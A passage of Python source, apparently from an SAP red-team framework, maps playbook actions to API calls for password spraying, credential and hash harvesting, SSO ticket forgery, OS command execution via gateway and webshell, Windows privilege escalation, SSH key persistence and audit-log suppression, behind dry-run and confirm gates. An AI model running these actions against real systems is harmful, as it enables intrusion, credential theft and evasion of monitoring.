            "destination_name": step.get("destination_name", ""),
        }, True)

    if action == "btp_create_user_on_target":
        # After a successful btp_test_destination flips logon_successful
        # AND has_sap_all, mint a SAPMAP user on the target ABAP via
        # the captured creds (BTP→on-prem lateral move).
        #   source_sid:       BTP:<uuid8>
        #   destination_name: synthetic BTP:<uuid8>::<dest_name>
        #   target_sid:       linked on-prem SID
        return ("POST", "/api/btp/create_user_on_target", {
            "source_sid": step.get("source_sid", ""),
            "destination_name": step.get("destination_name", ""),
            "target_sid": step.get("target_sid", ""),
        }, True)

    if action == "harvest_btp_creds":
        # On-prem → BTP harvest.  Refreshes node.oauth2_profiles
        # via OA2C_CLIENT[+_EXT] then scans the four sources for
        # BTP-shaped (client_id, client_secret, uaa_url) tuples.
        # Returns the candidate list in `result.candidates` (use
        # `capture: NAME` to bind it to a script variable so the
        # next step can mint with it).
        #   target: SAP node SID (must be ABAP for OA2C refresh)
        return ("POST", f"/api/node/{target}/harvest_btp_creds",
                {}, True)

    # -----------------------------------------------------------------
    # AutoPwn — full-landscape convergence loop
    # -----------------------------------------------------------------
    if action == "autopwn":
        # Launch the AutoPwn scan → exploit → enrich → propagate loop.
        # All knobs optional; defaults mirror the GUI's launcher.
        #   max_waves:        int  (default 5)
        #   include_lpe:      bool (default False)
        #   include_btp:      bool (default True)
        #   scan_gw:          bool (default True)
        #   scan_10kblaze:    bool (default False — slow multi-hop)
        #   scan_cve_31324:   bool (default True)
        #   scan_recon:       bool (default True)
        #   include_icmad_detection:       bool (default True)
        #   include_router_info_detection: bool (default True)
        #   include_dbcon_pivot: bool (default FALSE — issue #310 PR D;
        #                              opt-in because pivot creates
        #                              SAPMAP00 + dumps USR02/USR04/
        #                              UST04/USRBF2 on hdbcli-reachable
        #                              HANA tenants that may belong to
        #                              a different engagement.)
        return ("POST", "/api/actions/autopwn", {
            "max_waves": int(step.get("max_waves", 5)),
            "include_lpe": bool(step.get("include_lpe", False)),
            "include_btp": bool(step.get("include_btp", True)),
            "scan_gw": bool(step.get("scan_gw", True)),
            "scan_10kblaze": bool(step.get("scan_10kblaze", False)),
            "scan_cve_31324": bool(step.get("scan_cve_31324", True)),
            "scan_recon": bool(step.get("scan_recon", True)),
            "include_icmad_detection": bool(
                step.get("include_icmad_detection", True)),
            "include_router_info_detection": bool(
                step.get("include_router_info_detection", True)),
            # Issue #310 PR D — DBCON pivot is opt-in.  YAML scripts
            # must set ``include_dbcon_pivot: true`` explicitly to
            # run phase 4b; pre-PR-D the AutoPwnConfig dataclass
            # default was True so every scripted run executed it.
            "include_dbcon_pivot": bool(
                step.get("include_dbcon_pivot", False)),
            # Password-spray AutoPwn integration (issue #69, PR5).
            # Off by default; the operator opts in via this toggle.
            "include_password_spray": bool(
                step.get("include_password_spray", False)),
            "pwspray_cap_per_user": int(
                step.get("pwspray_cap_per_user", 1) or 1),
            "pwspray_abort_on_lockout": bool(
                step.get("pwspray_abort_on_lockout", True)),
            "pwspray_purple_mode": bool(
                step.get("pwspray_purple_mode", False)),
        }, True)

    # -----------------------------------------------------------------
    # Password spraying (issue #69, PR5)
    # -----------------------------------------------------------------
    if action == "password_spray":
        # Landscape-wide DIAG logon spray against every ABAP system
        # on the map.  Dry-run is the SAFE default so a playbook can
        # preview the pool + target matrix without opening sockets;
        # live spray requires dry_run=false AND
        # accept_lockout_risk=true (backend returns HTTP 400
        # accept_lockout_risk_required otherwise).
        #
        # Knobs (all optional):
        #   dry_run:              bool (default True)
        #   accept_lockout_risk:  bool (default False — must be True
        #                               AND dry_run=False for live)
        #   sids:                 list[str] OR comma-string  (issue
        #                         #107: new multi-SID scope — e.g.
        #                         ``sids: [S4H, NPL]`` or
        #                         ``sids: "S4H,NPL"``.  Blank/missing =
        #                         whole landscape.  Takes precedence
        #                         over single_sid when both are set.)
        #   single_sid:           str  (default "" = whole landscape;
        #                         legacy wire-field kept for back-compat
        #                         with pre-#107 playbooks — new YAML
        #                         should prefer `sids`.)
        #   include_production:   bool (default False)
        #   accept_production_risk: bool (default False — required
        #                                 for include_production=True)
        #   cap_per_user:         int  (default 1; clamped [1, 2])
        #   purple_mode:          bool (default False — adds USR02
        #                               baseline + readback + writes
        #                               purple_report.{md,html} loot)
        # Build the scope wire-fields.  Prefer `sids` if the step
        # provides it; fall back to `single_sid` for pre-#107 YAML.
        # Backend's _parse_spray_scope accepts either and normalises
        # (strip + upper + dedup + membership check), so we don't do
        # any of that work here — thin forwarder is deliberately
        # tolerant.
        _step_sids = step.get("sids")
        _step_single = (step.get("single_sid") or "").strip()
        _body_scope = {}
        if _step_sids is not None:
            _body_scope["sids"] = _step_sids
        elif _step_single:
            _body_scope["single_sid"] = _step_single
        return ("POST", "/api/actions/password_spray", {
            "dry_run": bool(step.get("dry_run", True)),
            "accept_lockout_risk": bool(
                step.get("accept_lockout_risk", False)),
            **_body_scope,
            "include_production": bool(
                step.get("include_production", False)),
            "accept_production_risk": bool(
                step.get("accept_production_risk", False)),
            "cap_per_user": int(step.get("cap_per_user", 1) or 1),
            "purple_mode": bool(step.get("purple_mode", False)),
        }, True)

    # -----------------------------------------------------------------
    # Logon-banner secret sweep (issue #68, PR4)
    # -----------------------------------------------------------------
    if action == "scan_logon_banners":
        # Landscape-wide DIAG logon-banner secret scan.  Pure read —
        # no account touched, no command executed, no lockout risk —
        # so no risk-ack gate.  Scope defaults to the whole landscape;
        # ``single_sid`` scopes to one SID (same semantics as
        # password_spray).  ``custom_patterns`` is the textarea blob
        # (string, one pattern per line, optional "SEV:" prefix) that
        # scan_text parses for tenant-specific keywords.
        #
        # Knobs (all optional):
        #   single_sid:      str  (default "" = whole landscape)
        #   custom_patterns: str  (default "" = catalogue only)
        return ("POST", "/api/actions/scan_logon_banners", {
            "single_sid":      (step.get("single_sid") or "").strip(),
            "custom_patterns": (step.get("custom_patterns") or ""),
        }, True)

    # -----------------------------------------------------------------
    # Node identity / metadata overrides
    # -----------------------------------------------------------------
    if action == "set_type":
        # Force node.system_type (e.g. "ABAP" / "JAVA" / "ABAP+JAVA"
        # / "WEB_DISPATCHER").  set_type=WEB_DISPATCHER also flips
        # node.is_web_dispatcher on for ICMAD severity + menu gating.
        return ("POST", f"/api/node/{target}/set_type", {
            "system_type": (step.get("system_type") or "").strip(),
        }, False)

    if action == "set_db_type":
        # Set node.db_type — used by GW SAPXPG SQL writer chain and
        # SecStore.  Codes: HDB, ADA, MSS, ORA, DB6.
        return ("POST", f"/api/node/{target}/set_db_type", {
            "db_type": (step.get("db_type") or "").strip(),
        }, False)

    if action == "set_os_type":
        # Force node.os_type — controls shell wrapping in every
        # OS-exec path.  Values like "Linux", "Windows NT", "AIX".
        return ("POST", f"/api/node/{target}/set_os_type", {
            "os_type": (step.get("os_type") or "").strip(),
        }, False)

    if action == "set_gw_source_ip":
        # Pin node.gw_source_ip — the source IP the GW SAPXPG F_SAP_INIT
        # advertises, so SAProuter/NAT runs don't hang at P3 (#79/#232).
        # "" clears it (auto-detect).  Every GW-touching exploit on this
        # node inherits it; no per-verb threading needed.
        return ("POST", f"/api/node/{target}/set_gw_source_ip", {
            "gw_source_ip": (step.get("gw_source_ip") or "").strip(),
        }, False)

    if action == "set_snc_name":
        # Set node.snc_partnername — the SNC partner name used for
        # authenticated SNC connections (mirrors the GUI "Add SNC Name"
        # override; the unauth harvest itself rides check_snc/add_system).
        # "" clears it.
        return ("POST", f"/api/node/{target}/set_snc_name", {
            "snc_partnername": (step.get("snc_partnername") or "").strip(),
        }, False)

    if action == "set_telnet_override":
        # Override the AS Java admin telnet host:port (5NN08) with a
        # tunnel endpoint.  Empty string clears the override.
        return ("POST", f"/api/node/{target}/set_telnet_override", {
            "telnet_override": (step.get("telnet_override") or "").strip(),
        }, False)

    # -----------------------------------------------------------------
    # Scan / discovery
    # -----------------------------------------------------------------
    if action == "standard_scan":
        # Standard-depth port + service scan on an existing node.
        # Lighter than deep_scan (no CVE probes) but populates
        # dispatcher / gateway / MS / ICM ports.
        return ("POST", f"/api/node/{target}/standard_scan", {}, True)

    if action == "rfc_system_info":
        # Unauthenticated SID probe on discovered ports.  Fills
        # node.sid / node.system_type when successful.
        return ("POST", f"/api/node/{target}/rfc_system_info", {}, True)

    if action == "check_default_creds":
        # Sequential DIAG probe of the 16 vendor-default credentials
        # (SAP*, DDIC, EARLYWATCH, TMSADM, …) across each known client.
        # Sequential by design to minimise lockout risk.
        return ("POST", f"/api/node/{target}/check_default_creds", {}, True)

    if action == "check_snc":
        # Read snc/enable + snc/data_protection/* profile params.
        return ("POST", f"/api/node/{target}/check_snc", {}, True)

    if action == "enum_clients":
        # DIAG-based enumeration of visible SAP clients on the node.
        return ("POST", f"/api/node/{target}/enum_clients", {}, True)

    if action == "client_roles":
        # Read T000 client roles table.
        return ("POST", f"/api/node/{target}/client_roles", {}, True)

    if action == "check_cve_22536":
        # ICMAD (CVE-2022-22536) — patch-table lookup + live smuggle
        # probe on every discovered ICM port.
        return ("POST", f"/api/node/{target}/check_cve_2022_22536", {},
                True)

    if action == "check_cve_22536_passive":
        # Issue #310 PR B — ICMAD (CVE-2022-22536) patch-table-only
        # verdict.  Reads SAP Note 3123396's fix-boundary table and
        # the node's kernel release/patch to return vulnerable /
        # fixed / unknown without sending the 82646-byte CL smuggle
        # probe that could affect OTHER ICM users on the same ICM
        # worker.  Safe to run in --read-only mode.
        #
        # ⚠️ Invariant (PR B adversarial-review finding #6): this
        # variant deliberately does NOT set
        # ``node.cve_2022_22536_vulnerable`` if the invasive
        # sibling already populated the flag.  The passive verdict
        # is scoped to kernel version and may be weaker than the
        # invasive wire-level probe.  If you need the flag armed,
        # run the invasive ``check_cve_22536``.
        return ("POST",
                f"/api/node/{target}/check_cve_2022_22536_passive",
                {}, True)

    if action == "icmad_acl_bypass":
        # D.2 — sweep 12 hand-picked admin/recon paths through the
        # ICMAD smuggle bypass.  Requires check_cve_22536 first.
        return ("POST", f"/api/node/{target}/icmad_acl_bypass", {
            "outer_path": step.get("outer_path", "/sap/wzip?aaa"),
        }, True)

    if action == "icmad_heapdump_pull":
        # D.3 — list available heap dumps (no `dump` field) or pull
        # a specific dump via the ICMAD smuggle bypass.
        payload = {"outer_path": step.get("outer_path", "/sap/wzip?aaa")}
        if step.get("dump"):
            payload["dump"] = step["dump"]
        return ("POST", f"/api/node/{target}/icmad_heapdump_pull",
                payload, True)

    # -----------------------------------------------------------------
    # ICM / Web Dispatcher
    # -----------------------------------------------------------------
    if action == "wd_rediscover":
        # Rescan a Web Dispatcher / ICM node for admin ports and
        # backend routes.
        return ("POST", f"/api/node/{target}/wd_rediscover", {}, True)

    if action == "wd_admin_set_credentials":
        # Store admin credentials for the ICM/WD admin UI.
        return ("POST", f"/api/node/{target}/wd_admin_set_credentials", {
            "username": step.get("username", ""),
            "password": step.get("password", ""),
        }, False)

    if action == "wd_admin_probe_defaults":
        # Probe default credentials against the ICM/WD admin UI.
        return ("POST", f"/api/node/{target}/wd_admin_probe_defaults",
                {}, True)

    if action == "wd_extract_icmauth":
        # Pull icmauth.txt (hashed webadmin credentials) via admin API.
        return ("POST", f"/api/node/{target}/wd_extract_icmauth", {},
                True)

    # -----------------------------------------------------------------
    # Windows LPE
    # -----------------------------------------------------------------
    if action == "check_windows_lpe":
        # Probe EfsPotato / GodPotato / MiniPlasma viability.
        return ("POST", f"/api/node/{target}/check_windows_lpe", {}, True)

    if action == "exploit_windows_lpe":
        # Run a shell command as NT AUTHORITY\SYSTEM via the best
        # viable Windows LPE.  DESTRUCTIVE.
        return ("POST", f"/api/node/{target}/exploit_windows_lpe", {
            "command": step.get("command", "whoami"),
            "av_evasion": bool(step.get("av_evasion", False)),
        }, True)

    # -----------------------------------------------------------------
    # MYSAPSSO2 ticket forgery + propagation
    # -----------------------------------------------------------------
    if action == "forge_ticket":
        # Forge a MYSAPSSO2 ticket impersonating an arbitrary user,
        # signed by the target's SAPSYS.pse.  DESTRUCTIVE — writes to
        # loot and (via propagate_ticket) enables SAP_ALL sessions
        # against every STRUSTSSO2-trusted receiver.
        payload = {
            "user": step.get("user", "SAP*"),
            "client": str(step.get("client", "100")),
            "validity_min": int(step.get("validity_min", 120)),
            "digest": step.get("digest", "sha256"),
        }
        if step.get("pin"):
            payload["pin"] = step["pin"]
        if step.get("recipient_sid"):
            payload["recipient_sid"] = step["recipient_sid"]
        if step.get("recipient_client"):
            payload["recipient_client"] = step["recipient_client"]
        return ("POST", f"/api/node/{target}/forge_ticket", payload,
                True)

    if action == "propagate_ticket":
        # Replay a forged ticket against one or more receivers.
        payload = {
            "ticket_index": int(step.get("ticket_index", 0)),
            "timeout": int(step.get("timeout", 10)),
        }
        if step.get("target_sids"):
            payload["target_sids"] = step["target_sids"]
        if step.get("channels"):
            payload["channels"] = step["channels"]
        return ("POST", f"/api/node/{target}/propagate_ticket", payload,
                True)

    if action == "forge_and_fanout":
        # Forge a ticket then auto-replay it against every trusted
        # receiver in state.trust_relations.  DESTRUCTIVE.
        payload = {
            "user": step.get("user", "SAP*"),
            "client": str(step.get("client", "100")),
            "validity_min": int(step.get("validity_min", 120)),
            "digest": step.get("digest", "sha1"),
            "timeout": int(step.get("timeout", 10)),
        }
        if step.get("recipient_sid"):
            payload["recipient_sid"] = step["recipient_sid"]
        if step.get("recipient_client"):
            payload["recipient_client"] = step["recipient_client"]
        if step.get("channels"):
            payload["channels"] = step["channels"]
        return ("POST", f"/api/node/{target}/forge_and_fanout", payload,
                True)

    if action == "discover_strustsso2":
        # Discover STRUSTSSO2 trust relationships on a pwned ABAP
        # node.  Populates state.trust_relations so forge_and_fanout
        # knows which receivers to hit.
        return ("POST", f"/api/node/{target}/discover_strustsso2", {},
                True)

    # -----------------------------------------------------------------
    # Table / transport / user extras
    # -----------------------------------------------------------------
    if action == "read_usrextid":
        # Read on-prem USREXTID (cert-CN → ABAP user mappings).
        return ("POST", f"/api/node/{target}/read_usrextid", {}, True)

    if action == "read_oa2c":
        # Read OA2C_CLIENT + OA2C_CLIENT_EXT — OAuth2 profiles for
        # BTP token minting.
        return ("POST", f"/api/node/{target}/read_oa2c", {}, True)

    if action == "verify_pp_impersonation":
        # After SCC PP analysis + USREXTID read, verify the SCC's
        # subject-pattern rule actually opens a session as the
        # impersonation-target ABAP user.
        return ("POST", f"/api/node/{target}/verify_pp_impersonation",
                {}, True)

    if action == "download_table":
        # Generic RFC_READ_TABLE download.  Fields defaults to * ,
        # max_rows caps result size.
        return ("POST", f"/api/node/{target}/download_table", {
            "table": (step.get("table") or "").strip(),
            "fields": step.get("fields", []),
            "where": (step.get("where") or "").strip(),
            "max_rows": int(step.get("max_rows", 500)),
        }, True)

    if action == "import_transport":
        # STMS transport import.  DESTRUCTIVE (dry_run=False installs
        # code on the target).  Note: zip payload must be handed to a
        # multipart upload; scripts can only trigger a dry-run over
        # an already-uploaded transport.  For full uploads use the
        # GUI's Import Transport menu.
        return ("POST", f"/api/node/{target}/import_transport", {
            "target_client": str(step.get("target_client", "001")),
            "dry_run": "1" if step.get("dry_run", True) else "0",
            "channel": step.get("channel", "auto"),
        }, True)

    if action == "create_tcpip_dest":
        # Create a TCP/IP RFC destination on a pwned ABAP node.  Used
        # to seed a Type-T destination that later SXPG calls will
        # bounce through.
        return ("POST", f"/api/node/{target}/create_tcpip_dest", {
            "destination": step.get("destination", ""),
            "host": step.get("host", ""),
            "program": step.get("program", ""),
        }, True)

    # -----------------------------------------------------------------
    # OS execution — direct + SAPControl OSExecute channel
    # -----------------------------------------------------------------
    if action == "exec_command":
        # Run a shell command via one of the three OS-exec channels:
        #   method=gateway    — GW SAPXPG (needs gw_vulnerable)
        #   method=sxpg       — authenticated SXPG (needs creds)
        #   method=cve_31324  — CVE-2025-31324 JSP webshell
        #   method=sapcontrol — SAPControl OSExecute pivot (Type-G).
        #                       Requires cached pivot on target.
        # cmdline auto-wraps in the target OS's shell.
        return ("POST", f"/api/node/{target}/exec_command", {
            "method": step.get("method", "gateway"),
            "cmdline": step.get("cmdline", ""),
            "command": step.get("command", ""),
            "params": step.get("params", ""),
        }, True)

    if action == "sapcontrol_osexecute":
        # Run a shell command via SAPControl OSExecute directly, using
        # a specified Type-G destination.  Synchronous — the SOAP
        # call blocks until the child exits.  Requires the connection
        # to be os_exec_verified (run test_rfc_single first).
        return ("POST", f"/api/node/{target}/sapcontrol_osexecute", {
            "destination_name": step.get("destination_name",
                                          step.get("destination", "")),
            "command": step.get("command", ""),
            "timeout": int(step.get("timeout", 30)),
        }, True)

    # -----------------------------------------------------------------
    # SSH lateral movement
    # -----------------------------------------------------------------
    if action == "ssh_harvest":
        # Phase 1 — enumerate OS users, exfiltrate SSH keys, parse
        # known_hosts + authorized_keys + config.
        return ("POST", f"/api/node/{target}/ssh_harvest", {
            "channel": step.get("channel", "auto"),
        }, True)

    if action == "ssh_test_keys":
        # Phase 2 — test harvested SSH keys against known targets.
        payload = {"channel": step.get("channel", "auto")}
        if step.get("keys"):
            payload["keys"] = step["keys"]
        if step.get("os_users"):
            payload["os_users"] = step["os_users"]
        return ("POST", f"/api/node/{target}/ssh_test_keys", payload,
                True)

    if action == "ssh_plant_key":
        # Phase 3 — plant SAPMAP SSH pubkey for persistence.
        # DESTRUCTIVE (writes authorized_keys).
        return ("POST", f"/api/node/{target}/ssh_plant_key", {
            "channel": step.get("channel", "auto"),
            "target_user": step.get("target_user", ""),
        }, True)

    # -----------------------------------------------------------------
    # SCC harvest via LPE
    # -----------------------------------------------------------------
    if action == "harvest_scc_hashes_via_lpe":
        # LPE-elevated harvest of SCC users.xml (needs root LPE
        # on a co-located node).
        return ("POST",
                f"/api/node/{target}/harvest_scc_hashes_via_lpe", {},
                True)

    if action == "harvest_cua_hashes":
        # Issue #337 — CUA IDoc hash harvester.  Reads EDIDC/EDIDD
        # (or calls IDOC_READ_COMPLETELY) for MESTYP='USERCLONE'
        # IDocs, parses the E1BPLOGOND segment, writes JTR + JSONL
        # loot.
        return ("POST",
                f"/api/node/{target}/harvest_cua_hashes", {},
                True)

    if action == "analyse_capabilities":
        # MITRE ATT&CK-style capability rules run against a pwned
        # node — outputs what's actionable given current state.
        return ("POST", f"/api/node/{target}/analyse_capabilities", {},
                True)

    # -----------------------------------------------------------------
    # Same-host co-located pivot (issue #70)
    # -----------------------------------------------------------------
    if action == "discover_colocated":
        # Enumerate SAP instances that share the target's host — read-only
        # recon over the OWNED node's OS-exec channel (the SAP process /
        # instance list).  Populates ``node.colocated_sids`` and plots a
        # dashed placeholder for each same-host sibling.
        #   target: an OWNED SAP node SID (needs an OS-exec channel)
        return ("POST", f"/api/node/{target}/discover_colocated", {}, True)

    if action == "pivot_colocated":
        # Pivot from an owned node to its same-host co-located sibling(s):
        # try each sibling's own RFC Gateway, falling back to a same-host
        # Secure-Store secret harvest through the owned node's OS-exec
        # channel (issue #70).  Creates a SAPMAP user on owned siblings —
        # DESTRUCTIVE, so it needs --confirm.  Run ``discover_colocated``
        # first (and scan the sibling) so there is a plotted same-host
        # target to pivot to.
        #   target:        the OWNED source SID
        #   colocated_sid: restrict to one sibling SID (optional; blank =
        #                  every plotted same-host sibling)
        return ("POST", f"/api/node/{target}/pivot_colocated", {
            "target_sid": step.get("colocated_sid", ""),
        }, True)

    # -----------------------------------------------------------------
    # Cleanup + landscape-wide sweeps
    # -----------------------------------------------------------------
    if action == "cleanup":
        # Delete every SAPMAP-created user on this node.
        return ("POST", f"/api/node/{target}/cleanup", {}, True)

    if action == "cleanup_all":
        # Delete SAPMAP-created users on every node.
        return ("POST", "/api/actions/cleanup_all", {}, True)

    if action == "propagate_all":
        # Retrieve RFCs + attempt propagation across every pwned node.
        return ("POST", "/api/actions/propagate_all", {}, True)

    if action == "check_all_ms":
        # Sweep MS_BETRUSTED across the landscape.
        return ("POST", "/api/actions/check_all_ms", {}, True)

    if action == "check_all_cve_6287":
        # Sweep CVE-2020-6287 across the landscape.
        return ("POST", "/api/actions/check_all_cve_6287", {}, True)

    if action == "check_all_cve_22536":
        # Sweep ICMAD across the landscape.
        return ("POST", "/api/actions/check_all_cve_22536", {}, True)

    if action == "check_all_router_info":
        # Sweep CVE-2017-12636 across every SAProuter node.
        return ("POST", "/api/actions/check_all_router_info", {}, True)

    if action == "check_all_ms_info_disclosure":
        # Sweep MS text/dump info leak across every ABAP / dual-stack
        # node.  Pure Java + SAProuters skipped by the backend gate.
        return ("POST",
                "/api/actions/check_all_ms_info_disclosure", {}, True)

    if action == "check_all_snc":
        # Sweep SNC configuration across the landscape.
        return ("POST", "/api/actions/check_all_snc", {}, True)

    if action == "check_all_vulns":
        # Meta-sweep: run every vuln check across the landscape.
        return ("POST", "/api/actions/check_all_vulns", {}, True)

    # -----------------------------------------------------------------
    # Tier 3 evasion — Virtual SAP Death Star (ptrace SAL suppressor)
    # -----------------------------------------------------------------
    # Requires the SAPMAP session to have been started with
    # --allow-evasion.  The arm step deploys Julian Petersohn's
    # sap_audit_hook.linux-x86_64 to /tmp on the target and
    # PTRACE_ATTACHes to every disp+work worker — clearly destructive,
    # so tier3_arm_death_star is in DESTRUCTIVE_ACTIONS (needs
    # --confirm on the CLI).  Disarm restores the INT3 bytes and
    # detaches — safe to run always.
    if action == "tier3_arm_death_star":
        return ("POST",
                 f"/api/node/{target}/tier3_sal_death_star_launch", {
            # Empty filter_classes → suppress ALL event classes
            # (matches the GUI's "leave field empty" behavior).
            "filter_classes": step.get("filter_classes", ""),
            # Optional operator-supplied PID.  Empty / omitted → let
            # the C hook auto-attach to every work-process (the
            # normal case).
            "target_pid": step.get("target_pid", ""),
            "skip_upload": bool(step.get("skip_upload", False)),
            "skip_compile": bool(step.get("skip_compile", False)),
            "verbose": bool(step.get("verbose", True)),
        }, True)

    if action == "tier3_disarm_death_star":
        return ("POST",
                 f"/api/node/{target}/tier3_sal_death_star_stop",
                 {}, True)

    if action == "cert_dest_probe":
        # Kernel-proxied HTTP call over a cert-authenticated SM59
        # destination.  For BTP-shaped hosts (target URL contains
        # hana.ondemand.com) this auto-enumerates cloud-side
        # destinations and flags cleartext on-prem credentials.
        return ("POST",
                 f"/api/node/{target}/cert_dest_probe", {
            "destination_name": step.get("destination", ""),
        }, True)

    # -----------------------------------------------------------------
    # State management
    # -----------------------------------------------------------------
    if action == "save_state":
        # Save the current session to states/<name>.sapmap.  When
        # name is omitted the auto-save path is used.
        return ("POST", "/api/state/save", {
            "name": (step.get("name") or "").strip(),
        }, True)

    if action == "load_state":
        # Load a session file from states/<name>.sapmap.
        return ("POST", "/api/state/load", {
            "name": (step.get("name") or "").strip(),
        }, True)

    if action == "mint_btp_token":
        # Exchange a captured (uaa_url, client_id, client_secret) at
        # XSUAA's /oauth/token for a BTP access token.  Stores the
        # result in api.btp_tokens keyed by the token's region (so
        # btp_pull_destinations_for_token can chain on top).
        #
        #   target:           SAP node SID the secret was harvested from
        #   from_harvest:     when True, auto-pick a candidate from
        #                     harvest_btp_candidates instead of taking
        #                     uaa_url/client_id/client_secret manually.
        #                     Default mode for the demo playbook so the
        #                     script runs end-to-end without copy-paste.
        #   candidate_index:  which harvest candidate to use when
        #                     from_harvest=True (default 0 = first).
        #   uaa_url:          XSUAA token endpoint (full URL or bare host)
        #   client_id:        OAuth client_id (from OA2C_CLIENT or paste)
        #   client_secret:    OAuth client_secret (from /OA2C/CS_*_NN
        #                     or paste; supports path:<file>)
        return ("POST", f"/api/node/{target}/mint_btp_token", {
            "from_harvest": step.get("from_harvest", False),
            "candidate_index": step.get("candidate_index", 0),
            "uaa_url": step.get("uaa_url", ""),
            "client_id": step.get("client_id", ""),
            "client_secret": _read_token(
                step.get("client_secret", "")),
        }, True)

    # -----------------------------------------------------------------
    # Issue #85 — lock guardrail verbs (scoping)
    # -----------------------------------------------------------------
    # The lock guardrail quarantines a host from any further automated
    # contact (scan / probe / RFC / exploit / propagation) while
    # keeping it visible in the map / diff / report.  These verbs make
    # locking scriptable so a playbook can carve out out-of-scope
    # hosts up front, or re-arm a lock after a time-boxed unlock
    # finishes.
    #
    # The matching HTTP endpoints are passive (safe on a locked host)
    # so an operator can always lock or unlock from a script.
    if action == "lock_host":
        # Lock a SAP node host.  All co-located SIDs on the same host
        # are covered automatically (host-scoped, not per-SID).
        #   target: SID of the SAP node to lock
        #   reason: free-text reason (recommended for team
        #           traceability — ends up in the lock record)
        return ("POST", f"/api/node/{target}/lock", {
            "reason": step.get("reason", ""),
            "by":     step.get("by", ""),
        }, True)

    if action == "unlock_host":
        # Unlock a SAP node host.  A non-empty reason is REQUIRED
        # (the backend rejects a blank reason with HTTP 400) — it
        # ends up in the audit log alongside who recorded it.
        #   target: SID of the SAP node to unlock
        #   reason: free-text (why the quarantine was lifted)
        return ("POST", f"/api/node/{target}/unlock", {
            "reason": step.get("reason", ""),
            "by":     step.get("by", ""),
        }, True)

    if action == "lock_scc":
        # Lock a SAP Cloud Connector host.  Any co-located SAP node on
        # the same box is covered too (same host-scoped policy).
        #   target: SCC host (IP or hostname — what the map shows)
        #   reason: free-text reason
        return ("POST", f"/api/scc/{target}/lock", {
            "reason": step.get("reason", ""),
            "by":     step.get("by", ""),
        }, True)

    if action == "unlock_scc":
        # Unlock a SAP Cloud Connector host.  Non-empty reason required.
        return ("POST", f"/api/scc/{target}/unlock", {
            "reason": step.get("reason", ""),
            "by":     step.get("by", ""),
        }, True)

    if action == "lock_hostcontrol":
        # Lock a SAP(Host)Control / Host Agent host (#91).  Host-scoped:
        # every co-located SAP system on the same box is covered too.
        #   target: Host Agent host (IP or hostname — what the map shows)
        #   reason: free-text reason
        return ("POST", f"/api/hostcontrol/{target}/lock", {
            "reason": step.get("reason", ""),
            "by":     step.get("by", ""),
        }, True)

    if action == "unlock_hostcontrol":
        # Unlock a SAP(Host)Control / Host Agent host.  Non-empty reason
        # required (the backend rejects a blank reason with HTTP 400).
        return ("POST", f"/api/hostcontrol/{target}/unlock", {
            "reason": step.get("reason", ""),
            "by":     step.get("by", ""),
        }, True)

    if action == "lock_btp_subaccount":
        # Lock a BTP subaccount (UUID-keyed, since a subaccount has no
        # host).  The destination-pull endpoints refuse to run against
        # a locked UUID; discovery (/api/btp/enumerate) stays open so
        # the map can still list what's out there.
        #   target: subaccount UUID (what the map shows)
        #   reason: free-text reason
        return ("POST", f"/api/btp/subaccount/{target}/lock", {
            "reason": step.get("reason", ""),
            "by":     step.get("by", ""),
        }, True)

    if action == "unlock_btp_subaccount":
        # Unlock a BTP subaccount.  Non-empty reason required.
        return ("POST", f"/api/btp/subaccount/{target}/unlock", {
            "reason": step.get("reason", ""),
            "by":     step.get("by", ""),
        }, True)

    if action == "lock_whitelist_add":
        # Add a rule to the auto-lock whitelist.  Pattern is an IP /
        # CIDR / hostname / domain suffix; the pre-scan filter refuses
        # to open a socket against a matching host, and the node-
        # creation funnel auto-locks it.
        #   pattern: e.g. "192.168.9.0/24", "ec2.amazonaws.com"
        #   scope:   "session" (default; this engagement's .sapmap only)
        #            or "global" (persisted across launches, independent
        #            of which .sapmap is loaded).  ``global: true`` is
        #            accepted as a shorthand.
        _scope = _whitelist_scope(step)
        _body = {"pattern": (step.get("pattern") or "").strip()}
        if _scope:
            _body["scope"] = _scope
        return ("POST", "/api/lock_whitelist", _body, True)

    if action == "lock_whitelist_remove":
        # Remove a whitelist rule by its ``pattern`` string.  Hosts
        # already locked by it stay locked (unlocking requires a
        # recorded reason — the #85 invariant); this just stops future
        # auto-(re)locking.
        #   scope:   "all" (default — remove from this session AND from
        #            the persistent global dotfile if it is there),
        #            "session" (this engagement only; global file
        #            untouched), or "global" (same as "all").
        _scope = _whitelist_scope(step)
        _body = {"pattern": (step.get("pattern") or "").strip()}
        if _scope:
            _body["scope"] = _scope
        return ("DELETE", "/api/lock_whitelist", _body, True)

    raise ValueError(f"Unknown action: {action}")


def _read_token(value: str) -> str:
    """Load a secret value from disk when it's prefixed with
    `path:`; return it verbatim otherwise.  Lets scripts reference
    long JWTs / client secrets via a file path so the YAML stays
    short and the secret doesn't have to live in version control.

    File-load failures are reported on stderr / the SAPMAP console
    so the operator can correlate "uaa_url/client_id/client_secret
    are required" with the actual root cause (missing file, bad
    permissions, blank file, …) instead of guessing.
    """
    if isinstance(value, str) and value.startswith("path:"):
        path = value[5:].strip()
        try:
            with open(os.path.expanduser(path), "r") as fh:
                content = fh.read().strip()
        except FileNotFoundError:
            print(f"[SCRIPT] ERROR: secret file not found at "
                  f"{path!r} — fill it in (echo '<secret>' > "
                  f"{path}) before running the playbook.")
            return ""
        except Exception as e:
            print(f"[SCRIPT] ERROR: cannot read secret from "
                  f"{path!r}: {e}")
            return ""
        if not content:
            print(f"[SCRIPT] WARNING: secret file {path!r} exists "
                  f"but is empty — value will be treated as missing.")
        return content
    return value or ""


# Exploitation actions — these require an explicit --confirm on the CLI
# to execute.  Running them without confirmation is a no-op with a
# clearly-logged skip, so a playbook can safely be dry-run end-to-end
# (discovery + data-read) and then re-run with --confirm to land the
# exploitation stage.
DESTRUCTIVE_ACTIONS = {
    "exploit_cve_31324",
    "exploit_cve_42884",      # drops + verifies a JSP webshell (mode=dropshell)
    "create_user_java",
    "scc_extract_keystore",   # pulls full backup + writes crown-jewels loot
    "harvest_scc",            # writes files to /tmp on target host
    "exploit_copyfail",       # legacy alias — patches /usr/bin/su page cache
    "exploit_linux_lpe",      # auto-picker: Copy Fail or Dirty Frag
    "exploit_windows_lpe",    # SYSTEM via EfsPotato / GodPotato / MiniPlasma
    "forge_ticket",           # writes forged MYSAPSSO2 to loot
    "forge_and_fanout",       # forge + auto-replay against trusted receivers
    "ssh_plant_key",          # writes authorized_keys — persistence marker
    "import_transport",       # STMS transport import (only dry_run is safe)
    "autopwn",                # full scan → exploit → propagate loop
    "tier3_arm_death_star",   # writes 91 KB binary, ptrace-patches disp+work text
